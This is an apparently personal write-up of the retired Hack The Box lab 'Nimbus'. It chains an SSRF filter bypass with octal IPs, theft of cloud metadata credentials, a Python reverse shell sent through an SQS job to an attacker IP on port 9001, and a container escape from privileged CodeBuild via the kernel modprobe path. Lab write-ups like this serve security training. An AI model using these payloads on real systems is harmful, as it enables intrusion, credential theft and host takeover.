---
title: "Nimbus - HTB Write-up (SSRF → AWS metadata → CodeBuild → root)"
published: 2026-11-18
description: "This write-up documents the path I followed on Nimbus, from the initial web enumeration to the root flag through the AWS-compatible services the applicatio…"
image: "/img/htb/solved/nimbus.png"
tags: [htb, nimbus, linux, hard, ssrf, aws, cloud, sqs, codebuild, container-escape]
category: "network"
draft: false
---

> [!NOTE]
> **OS:** Linux · **Difficulty:** Hard · **Released:** 20 Jun 2026 · **Status:** Retired
>
> **Chain:** SSRF → cloud metadata → AWS role → SQS → worker RCE → internal AWS → privileged CodeBuild → host root

This write-up documents the path I followed on Nimbus, from the initial web enumeration to the root flag through the AWS-compatible services the application exposes. The important part is understanding how each finding leads to the next one - not just copying commands and hoping they work.

## 1. Initial enumeration

A full port scan:

```bash
nmap -p- --min-rate=3000 10.129.245.218
```

![nmap full-port scan - only 22 (SSH) and 80 (HTTP) open, host is nimbus.htb](/img/htb/nimbus/01-nmap.png)

Only SSH (22) and HTTP (80) are open, and the scan already reveals the virtual host `nimbus.htb`:

```bash
echo "10.129.245.218 nimbus.htb" | sudo tee -a /etc/hosts
```

The app presents itself as **"Nimbus - Internal job scheduler"**, running scheduled/on-demand jobs across a worker fleet. The interesting features are **Submit Job** and **Sign In**.

![Nimbus home page - an internal job scheduler](/img/htb/nimbus/02-homepage.png)

The footer references a `healthcheck`. Requesting `/api/v1/health` shapes the rest of the box:

![/api/v1/health - queue, scheduler and storage all point at aws.nimbus.htb](/img/htb/nimbus/03-health.png)

Every backend service (**queue**, **scheduler**, **storage**) points at `http://aws.nimbus.htb` - an AWS-compatible API behind the app:

```bash
echo "10.129.245.218 aws.nimbus.htb" | sudo tee -a /etc/hosts
```

## 2. SSRF in the job preview

**Submit Job** fetches a job from a raw Git URL (or pasted YAML). The form warns *"internal addresses and metadata endpoints are blocked"* - a blocklist worth probing.

![Submit Job - By URL fetches a raw Git URL server-side](/img/htb/nimbus/04-submitjob.png)

An external callback confirms the server fetches the URL:

```text
http://<your-oast-domain>/?a=test.yaml
```

![Preview - "Could not fetch URL." A useful oracle](/img/htb/nimbus/05-preview-error.png)

Loopback (`http://127.0.0.1/?a=test.yaml`) returns a *different* response - the fetcher reaches internal services, and the blocklist is naive string matching.

### 2.1 Bypassing the filter with octal IPs

`127.0.0.1` in octal is `0177.00.00.01`:

```text
http://0177.00.00.01/?a=test.yaml
```

URL parsers and filters rarely normalise IPs the same way: the filter sees an unknown string, the HTTP client resolves loopback.

### 2.2 Cloud metadata

The EC2 metadata service at `169.254.169.254/latest/meta-data/`, in octal, is `0251.0376.0251.0376`. URL-encoded through the form:

```text
http%3A%2F%2F0251.0376.0251.0376%2Flatest%2Fmeta-data%2F%3Fa%3Dtest.yaml
```

The metadata service returned temporary AWS credentials for the instance role.

> [!WARNING]
> Never publish live credentials. The returned values are omitted; everything below reads them from a local `creds.json`.

## 3. AWS identity & permissions

```python
import boto3, json
creds = json.load(open("creds.json"))
session = boto3.Session(
    aws_access_key_id=creds["AccessKeyId"],
    aws_secret_access_key=creds["SecretAccessKey"],
    aws_session_token=creds["Token"],
    region_name="us-east-1",
)
endpoint = "http://aws.nimbus.htb"
sts = session.client("sts", endpoint_url=endpoint)
print("CALLER:", sts.get_caller_identity()["Arn"])
```

```text
arn:aws:sts::847219365028:assumed-role/nimbus-web-role/i-0a1b2c3d4e5f6789a
```

The role is `nimbus-web-role`. Checking which services it can touch:

```text
[ALLOWED] sqs.list_queues
[DENIED]  s3.list_buckets
[DENIED]  lambda.list_functions
[DENIED]  dynamodb.list_tables
[DENIED]  sns.list_topics
[DENIED]  codebuild.list_projects
```

Only **SQS** is open. Listing queues:

```text
http://aws.nimbus.htb/847219365028/nimbus-jobs
```

The whole game: **what consumes this queue, and what does it do with the messages?**

## 4. Worker - SQS to code execution

The worker loads job messages with an unsafe YAML loader and runs the `script` field:

```python
yaml.load(body, Loader=yaml.Loader)
# ...
subprocess.run(["python3", "-c", script], ...)
```

The web role needs **no** CodeBuild/EC2 permission - only SQS write, and the worker trusts the message. Fields: `name`, `runtime`, `script` (executed as Python).

## 5. Shell on the worker

Listener (`nc -lvnp 9001`), confirm `tun0`, then send a job whose `script` is a reverse shell:

```python
import boto3, json
creds = json.load(open("creds.json"))
session = boto3.Session(
    aws_access_key_id=creds["AccessKeyId"],
    aws_secret_access_key=creds["SecretAccessKey"],
    aws_session_token=creds["Token"], region_name="us-east-1")
sqs = session.client("sqs", endpoint_url="http://aws.nimbus.htb")
queue_url = "http://aws.nimbus.htb/847219365028/nimbus-jobs"

ip, port = "10.10.16.180", 9001
script = (
    "import socket,subprocess,os;"
    "s=socket.socket();"
    f"s.connect(('{ip}',{port}));"
    "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
    "subprocess.call(['/bin/bash','-i'])"
)
msg = {"name": "r1", "runtime": "python3.11", "script": script}
print(sqs.send_message(QueueUrl=queue_url, MessageBody=json.dumps(msg))["MessageId"])
```

The worker polls on a timer; once the callback lands, upgrade the PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

## 6. Worker → internal AWS services

The worker environment exposes:

```text
QUEUE_URL=http://aws.nimbus.htb/847219365028/nimbus-jobs
AWS_ENDPOINT_URL=http://aws.nimbus.htb
```

Internal resolution (`getent hosts floci` → `172.18.0.2`) means the AWS-compatible service is reachable directly at `http://floci:4566`. Querying identity through the **internal** endpoint returns a far more powerful principal:

```text
arn:aws:iam::847219365028:root
```

The internal endpoint does not enforce the same identity/permission boundary as the public one. From here I focused on **CodeBuild**.

## 7. Privileged CodeBuild

Local CodeBuild builds containers with `privilegedMode=True`. A diagnostic build runs as UID 0 with a broad capability set:

```text
Uid: 0 0 0 0
CapEff: 000001ffffffffff
NoNewPrivs: 0
```

And `/proc/sys/kernel/modprobe` is **writable**. The root filesystem is an OverlayFS mount whose `upperdir` points at the host-side backing store:

```text
upperdir=/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/<ID>/fs
```

The snapshot ID changes per build, so extract it dynamically from `/proc/mounts` rather than hardcoding it.

## 8. Host execution & root flag

The build writes a payload under `/tmp`, resolves the OverlayFS `upperdir`, and points `/proc/sys/kernel/modprobe` at the **host-side** path of that payload. Triggering an invalid executable format makes the kernel invoke the module helper - running the payload on the **host** as root.

```text
Connection received on 10.129.245.218 59434
17f2aca4246fcc19c6fb019c364ff097
```

That is the **root flag** - the host-level payload executed and read `/root/root.txt`.

> [!TIP]
> The recorded evidence confirms the root-flag callback, not a fully interactive root shell. I keep that distinction explicit rather than claiming a shell without a verified `id`/`whoami`.

## 9. Takeaways

- **SSRF is not just HTTP.** Think internal services, loopback, cloud metadata, and alternate IP encodings. A string blocklist is not address validation.
- **Short-lived cloud creds still move laterally** when the role is over-scoped.
- **Queue consumers are attack surface** - if a worker executes message fields, queue-write is code execution.
- **Container root ≠ host root.** What mattered was privileged build config, capabilities, a writable kernel interface, and the OverlayFS-to-host mapping.

**Full chain:** `SSRF → cloud credentials → SQS → worker RCE → internal AWS → privileged CodeBuild → host root`.
